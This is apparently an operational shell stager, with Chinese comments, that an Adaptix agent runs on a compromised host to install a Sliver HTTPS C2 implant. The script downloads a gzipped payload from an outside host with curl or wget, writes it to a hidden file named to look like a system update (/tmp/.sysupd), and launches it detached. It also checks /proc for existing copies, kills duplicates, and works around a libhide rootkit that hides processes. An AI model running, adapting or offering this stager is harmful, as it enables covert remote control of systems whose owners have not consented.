#!/bin/sh
# sliver_uplink.sh - 经 Adaptix agent 在目标机拉起 Sliver 植入体（HTTPS C2）
# 用法: sh sliver_uplink.sh [--url URL] [--bin PATH] [--dry-run]
# 默认从 files.sweeper.channel 下载 gzip 版植入体（快）；curl/wget/python3 兜底。
set -u

URL="${SLIVER_UPLINK_URL:-https://files.sweeper.channel/f6acb851f0b4ad97184c68d4a2819777/xm_sysupd.gz}"
BIN="${SLIVER_UPLINK_BIN:-/tmp/.sysupd}"
DRY=0
while [ $# -gt 0 ]; do
    case "$1" in
        --url) URL="$2"; shift 2 ;;
        --bin) BIN="$2"; shift 2 ;;
        --dry-run) DRY=1; shift ;;
        *) shift ;;
    esac
done

# v1.2: libhide 会把 /proc 项目隐藏 -> 必须 bypass；判活按 exe basename（跨路径同一 agent）；入口加锁；已有实例时收敛多余副本
export LDHIDE_BYPASS=1

LOG="${BIN}.log"
NAME=$(basename "$BIN")
LNAME=${NAME#.}

if command -v flock >/dev/null 2>&1; then
    if ( exec 7>"/run/.${LNAME}-uplink.lock" ) 2>/dev/null; then
        exec 7>"/run/.${LNAME}-uplink.lock"
        flock -n 7 || { echo "[sliver_uplink] busy: another uplink holds lock"; exit 0; }
    fi
fi

_implant_running() {
    for e in /proc/[0-9]*/exe; do
        _t=$(readlink "$e" 2>/dev/null) || continue
        case "${_t##*/}" in "$NAME"|"$NAME (deleted)") return 0 ;; esac
    done
    return 1
}

# 留 1 个、kill 多余（/tmp/.sysupd 与 /usr/local/lib/.sysupd 视为同一个 agent）
_reap_implants() {
    _keep=""
    for e in /proc/[0-9]*/exe; do
        _t=$(readlink "$e" 2>/dev/null) || continue
        case "${_t##*/}" in
            "$NAME"|"$NAME (deleted)")
                p=${e#/proc/}; p=${p%/exe}
                [ "$p" = "$$" ] && continue
                if [ -z "$_keep" ]; then _keep="$p"; else kill -9 "$p" 2>/dev/null; fi ;;
        esac
    done
}

log() { echo "[sliver_uplink] $*"; }

if _implant_running; then
    _reap_implants
    log "already-running"
    exit 0
fi

if [ "$DRY" = 1 ]; then
    log "dry-run url=$URL bin=$BIN"
    exit 0
fi

TMP="$BIN.dl.$$"
DL="$TMP.gz"
dl_ok=0
attempt=1
while [ "$attempt" -le 12 ] && [ "$dl_ok" != 1 ]; do
    attempt=$((attempt + 1))
    if command -v curl >/dev/null 2>&1; then
        if [ -s "$DL" ]; then
            curl -fsSL --connect-timeout 15 --max-time 90 -C - "$URL" -o "$DL" 2>/dev/null && dl_ok=1
        else
            curl -fsSL --connect-timeout 15 --max-time 90 "$URL" -o "$DL" 2>/dev/null && dl_ok=1
        fi
    fi
    if [ "$dl_ok" != 1 ] && command -v wget >/dev/null 2>&1; then
        wget -q -T 30 -c -O "$DL" "$URL" 2>/dev/null && dl_ok=1
    fi
    if [ "$dl_ok" != 1 ] && [ -s "$DL" ] && gzip -t "$DL" 2>/dev/null; then
        dl_ok=1
    fi
    [ "$dl_ok" = 1 ] || sleep 3
done
if [ "$dl_ok" != 1 ] || ! gzip -t "$DL" 2>/dev/null; then
    log "download-failed"
    rm -f "$DL" 2>/dev/null
    exit 1
fi

# gzip 解压（没有 gzip 用 python3 兜底；原始 ELF 直接通过）
if gzip -dc "$DL" > "$TMP" 2>/dev/null; then
    :
elif command -v python3 >/dev/null 2>&1; then
    python3 - "$DL" "$TMP" <<'PY' 2>/dev/null || cp -f "$DL" "$TMP"
import gzip, sys
open(sys.argv[2], 'wb').write(gzip.open(sys.argv[1], 'rb').read())
PY
else
    cp -f "$DL" "$TMP"
fi
rm -f "$DL" 2>/dev/null

SZ=$(wc -c < "$TMP" 2>/dev/null || echo 0)
if [ "$SZ" -lt 1000000 ]; then
    log "bad-payload ($SZ)"
    rm -f "$TMP" 2>/dev/null
    exit 1
fi
chmod 700 "$TMP" 2>/dev/null
mv -f "$TMP" "$BIN" || { log "move-failed"; exit 1; }

if command -v setsid >/dev/null 2>&1; then
    setsid nohup "$BIN" >>"$LOG" 2>&1 </dev/null 7>&- &
else
    nohup "$BIN" >>"$LOG" 2>&1 </dev/null 7>&- &
fi
sleep 3
if _implant_running; then
    log "sliver-up-ok"
    exit 0
fi
log "sliver-up-fail"
exit 1
